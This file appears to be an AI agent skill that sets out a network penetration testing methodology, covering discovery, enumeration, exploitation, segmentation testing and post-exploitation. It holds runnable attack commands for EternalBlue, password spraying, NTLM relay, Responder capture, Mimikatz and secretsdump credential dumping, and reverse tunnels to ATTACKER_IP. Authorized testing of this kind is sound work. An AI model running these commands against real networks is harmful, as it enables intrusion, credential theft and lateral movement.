---
name: network-testing-methodology
description: >
  Internal/external network penetration testing approach, network discovery,
  service enumeration, vulnerability identification, exploitation,
  post-exploitation, network segmentation testing, VLAN hopping, firewall
  rule testing. Use when performing network-level penetration testing.
---

# Network Testing Methodology

## Purpose

Provide a structured methodology for both internal and external network
penetration testing. Covers network discovery, service enumeration,
vulnerability identification and exploitation, network segmentation
validation, VLAN hopping, firewall rule testing, and post-exploitation
activities within network environments.

## Prerequisites

- Written authorization with IP ranges and network segments in scope
- Testing position defined: external (internet-facing) or internal (on-LAN)
- Network scanning tools: Nmap, Masscan, Nessus/OpenVAS
- Exploitation tools: Metasploit, Impacket, CrackMapExec
- Network tools: Wireshark, Responder, tcpdump, netcat
- For internal tests: physical or VPN access to the target network
- IP address assigned within authorized testing range
- Emergency contacts for network operations team

## Core Workflow

### Phase 1 -- Pre-Engagement Network Scoping

Define the network testing boundaries.

**External test scope:**
```
- Public IP ranges (CIDR notation)
- Domain names and subdomains
- External-facing services (web, mail, VPN, DNS)
- Cloud-hosted infrastructure
- Exclusions: shared hosting IPs, CDN IPs, third-party services
```

**Internal test scope:**
```
- Internal IP ranges and VLANs
- Active Directory domain(s)
- Network segments (server, workstation, DMZ, management)
- Wireless networks (if included)
- Out-of-scope: production-critical systems, SCADA/ICS (unless specified)
```

**Checklist:**
- [ ] IP ranges documented and verified
- [ ] Testing position confirmed (external/internal)
- [ ] Network diagram obtained (if gray/white box)
- [ ] Exclusions clearly documented
- [ ] Testing window agreed upon
- [ ] Rate limits or scan speed restrictions noted
- [ ] Incident response contacts available

### Phase 2 -- Network Discovery

Identify live hosts and map the network topology.

```bash
# External network discovery
# Start with passive DNS and certificate transparency
amass enum -passive -d target.com
crt.sh query: %.target.com

# ICMP sweep (may be blocked externally)
nmap -sn -PE 203.0.113.0/24 -oA icmp-sweep

# TCP discovery (more reliable than ICMP)
nmap -sn -PS21,22,25,80,443,445,3389,8080 203.0.113.0/24 -oA tcp-sweep
masscan 203.0.113.0/24 -p80,443,22,21,25 --rate 1000 -oG masscan-results.txt

# Internal network discovery
# ARP scan (fastest for local subnet)
arp-scan -l -I eth0
netdiscover -r 10.0.0.0/24 -p

# Multi-subnet discovery
nmap -sn 10.0.0.0/24 10.1.0.0/24 10.2.0.0/24 -oA internal-sweep

# OS fingerprinting
nmap -O --osscan-guess -oA os-fingerprint TARGET_IP

# Trace network paths to identify segmentation
traceroute -T -p 443 target_ip
```

### Phase 3 -- Service Enumeration

Enumerate services on discovered hosts.

```bash
# Full TCP port scan
nmap -sV -sC -p- -T4 --min-rate 1000 -oA full-tcp TARGET_RANGE

# Top UDP ports
nmap -sU --top-ports 100 -oA udp-scan TARGET_RANGE

# Targeted service enumeration
# SMB enumeration
nmap --script smb-enum-shares,smb-enum-users,smb-os-discovery \
     -p 445 TARGET_RANGE -oA smb-enum
smbclient -L //TARGET_IP/ -N
enum4linux -a TARGET_IP

# SNMP enumeration
nmap -sU -p 161 --script snmp-info,snmp-interfaces,snmp-processes \
     TARGET_RANGE -oA snmp-enum
snmpwalk -v2c -c public TARGET_IP system
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt \
    TARGET_RANGE

# DNS enumeration
nmap --script dns-zone-transfer -p 53 DNS_SERVER
dig axfr target.com @DNS_SERVER
dnsrecon -d target.com -t axfr

# LDAP enumeration
nmap --script ldap-search,ldap-rootdse -p 389,636 TARGET_IP
ldapsearch -x -H ldap://TARGET_IP -b "dc=target,dc=com"

# NFS enumeration
showmount -e TARGET_IP
nmap --script nfs-ls,nfs-showmount -p 111,2049 TARGET_IP

# RDP enumeration
nmap --script rdp-enum-encryption -p 3389 TARGET_RANGE

# Web service enumeration
nikto -h TARGET_IP -p 80,443,8080,8443
whatweb TARGET_IP
```

### Phase 4 -- Vulnerability Identification

Identify exploitable vulnerabilities.

```bash
# Automated vulnerability scanning
nmap --script vuln -oA vuln-scan TARGET_RANGE

# Nessus scan (if available)
# Configure scan policy: Network Scan or Advanced Scan
# Export results in .nessus format for analysis

# OpenVAS scan
# Configure target and scan config
# Run scan and export results

# Manual vulnerability identification
# Check service versions against CVE databases
searchsploit "service version"
searchsploit --nmap full-tcp.xml

# Test for common network vulnerabilities
# MS17-010 (EternalBlue)
nmap --script smb-vuln-ms17-010 -p 445 TARGET_RANGE

# BlueKeep (CVE-2019-0708)
nmap --script rdp-vuln-ms12-020 -p 3389 TARGET_RANGE

# SSL/TLS vulnerabilities
testssl.sh TARGET_IP:443
nmap --script ssl-enum-ciphers,ssl-heartbleed -p 443 TARGET_IP

# Default credentials
# Check web interfaces, SSH, FTP, databases, SNMP
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
      -P /usr/share/seclists/Passwords/Common-Credentials/top-20-common-SSH-passwords.txt \
      TARGET_IP ssh

# Null session testing
rpcclient -U "" -N TARGET_IP
smbclient -L //TARGET_IP/ -U "" -N
```

### Phase 5 -- Exploitation

Exploit confirmed vulnerabilities.

```bash
# Metasploit exploitation
msfconsole -q
# search for exploit module
# use exploit/windows/smb/ms17_010_eternalblue
# set RHOSTS TARGET_IP
# set LHOST ATTACKER_IP
# run

# Password attacks
# Spray credentials across network services
crackmapexec smb TARGET_RANGE -u users.txt -p 'Company2024!' --continue-on-success
crackmapexec winrm TARGET_RANGE -u admin -p password_list.txt

# Responder (internal testing - capture credentials)
sudo responder -I eth0 -wrf
# Captured NTLMv2 hashes can be cracked or relayed

# NTLM relay attack
sudo ntlmrelayx.py -tf targets.txt -smb2support
# Trigger authentication to your IP via Responder or other means

# Impacket tools
# PSExec
psexec.py domain/user:password@TARGET_IP
# WMIExec
wmiexec.py domain/user:password@TARGET_IP
# SMBExec
smbexec.py domain/user:password@TARGET_IP

# Database exploitation
# MSSQL
mssqlclient.py domain/user:password@TARGET_IP -windows-auth
# enable_xp_cmdshell
# xp_cmdshell whoami
```

### Phase 6 -- Network Segmentation Testing

Validate network isolation and access controls.

```bash
# Test VLAN isolation
# From each VLAN, attempt to reach other VLANs
nmap -sn 10.0.1.0/24  # Server VLAN from workstation VLAN
nmap -sn 10.0.2.0/24  # Management VLAN from workstation VLAN
nmap -sn 172.16.0.0/24 # DMZ from internal network

# VLAN hopping - Switch Spoofing
# Use Yersinia to send DTP (Dynamic Trunking Protocol) frames
yersinia dtp -attack 1 -interface eth0
# If successful, the port becomes a trunk and all VLANs are accessible

# VLAN hopping - Double Tagging
# Craft double-tagged 802.1Q frames
# Requires attacker on native VLAN
scapy
# sendp(Ether()/Dot1Q(vlan=1)/Dot1Q(vlan=100)/IP(dst="target")/ICMP())

# Firewall rule testing
# Test allowed/blocked ports between segments
for port in 21 22 23 25 53 80 110 135 139 443 445 1433 3306 3389 5432 8080; do
    nc -zv -w2 TARGET_IP $port 2>&1 | grep -E "open|succeeded"
done

# Test ACL bypass techniques
# Source port manipulation
nmap -g 53 TARGET_IP  # Use source port 53 (DNS)
nmap -g 80 TARGET_IP  # Use source port 80 (HTTP)

# Fragment-based evasion
nmap -f TARGET_IP     # Fragment packets
nmap --mtu 8 TARGET_IP # Small MTU fragmentation

# Test egress filtering
# Can internal hosts reach arbitrary external services?
# Test common ports: 80, 443, 53, 22, 8080
# Test uncommon ports: 4444, 8888, 9001
curl -s http://external-server:PORT/test
```

### Phase 7 -- Post-Exploitation and Lateral Movement

Expand access after initial compromise.

```bash
# Credential harvesting
# Dump local password hashes
secretsdump.py domain/admin:password@TARGET_IP

# Mimikatz (on compromised Windows host)
# privilege::debug
# sekurlsa::logonpasswords
# lsadump::sam

# Network pivoting
# SSH tunnel
ssh -D 9050 user@compromised_host
proxychains nmap -sT -Pn -p 445 INTERNAL_TARGET

# Chisel tunnel
# On attacker: chisel server --reverse --port 8080
# On compromised: chisel client ATTACKER_IP:8080 R:1080:socks

# Lateral movement
crackmapexec smb INTERNAL_RANGE -u admin -H NTLM_HASH --exec-method wmiexec -x "whoami"

# Network traffic analysis
# Capture and analyze traffic from compromised position
tcpdump -i eth0 -w internal-capture.pcap
# Look for: cleartext protocols, broadcast traffic, internal services
```

## Quick Reference

| Testing Phase         | External Focus                  | Internal Focus                 |
|-----------------------|---------------------------------|--------------------------------|
| Discovery             | DNS, CT logs, port scanning     | ARP scan, ping sweep, SNMP    |
| Enumeration           | Web, mail, VPN, DNS             | SMB, LDAP, NFS, AD, databases |
| Vulnerability ID      | Public CVEs, web vulns          | Misconfigs, default creds     |
| Exploitation          | Public exploits, web attacks    | Credential attacks, relay     |
| Post-exploitation     | Pivot to internal (if possible) | Lateral movement, priv esc    |
| Segmentation          | DMZ isolation                   | VLAN isolation, ACLs          |

| Protocol  | Port(s)       | Enumeration Tool              | Common Findings           |
|-----------|---------------|-------------------------------|---------------------------|
| SMB       | 445, 139      | CrackMapExec, enum4linux      | Null sessions, EternalBlue|
| LDAP      | 389, 636      | ldapsearch, nmap scripts      | Anonymous bind            |
| SNMP      | 161/udp       | onesixtyone, snmpwalk         | Default community strings |
| DNS       | 53            | dig, dnsrecon                 | Zone transfers            |
| RDP       | 3389          | nmap scripts, crowbar         | BlueKeep, weak passwords  |
| SSH       | 22            | nmap, hydra                   | Weak passwords, old versions|
| NFS       | 2049, 111     | showmount, nmap scripts       | Open exports              |
| MSSQL     | 1433          | Impacket, nmap scripts        | SA blank password         |
| MySQL     | 3306          | nmap scripts, mysql client    | Remote root access        |

## Constraints

- Scan speed must respect network capacity; coordinate with network ops
- Never scan systems outside the authorized IP ranges
- Document all scan times and source IPs for correlation with logs
- Exploitation attempts must be logged with timestamps
- VLAN hopping tests may cause network disruption; inform network team
- Responder/relay attacks will capture credentials from non-target systems
- Internal testing requires trusted insider position; document assumptions
- Rate-limit password attacks to avoid account lockouts
- Do not modify firewall rules or network configurations
- Clean up all tunnels, shells, and tools after testing
